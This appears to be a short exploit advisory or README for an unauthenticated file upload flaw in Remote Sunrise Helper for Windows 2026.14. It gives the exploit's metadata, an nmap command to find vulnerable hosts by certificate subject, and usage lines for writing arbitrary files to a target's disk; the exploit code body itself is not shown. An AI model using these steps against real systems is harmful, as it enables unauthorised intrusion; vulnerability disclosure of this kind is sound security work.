# Remote Sunrise Helper for Windows 2026.14 - Unauthenticated File Upload
Remote Sunrise Helper for Windows 2026.14 - Unauthenticated File Upload

```
#!/usr/bin/env python3
# Exploit Title: Remote Sunrise Helper for Windows 2026.14 - Unauthenticated File Upload
# Date: 2026-04-20
# Exploit Author: Chokri Hammedi
# Software: https://rs.ltd/latest.php?os=win
# Vendor: https://rs.ltd/
# Version: 2026.14
# Tested on: Windows 10 / Windows 11
#
# Identification:
# nmap -p- -T4 <target> --script ssl-cert
# Look for SSL cert with subject: CN=SecureHTTPServer/O=Evgeny Cherpak/C=US
```

## Usage:
```
Usage: poc.py <target_ip> <api_port> <local_file> <remote_path>
Example: poc.py 192.168.1.103 49737 payload.txt 'C:/Users/Public/pwned.txt'

```
<img width="946" height="116" alt="image" src="https://github.com/user-attachments/assets/3fff5ab1-de0e-423e-adb2-bc8ee6e532d0" />
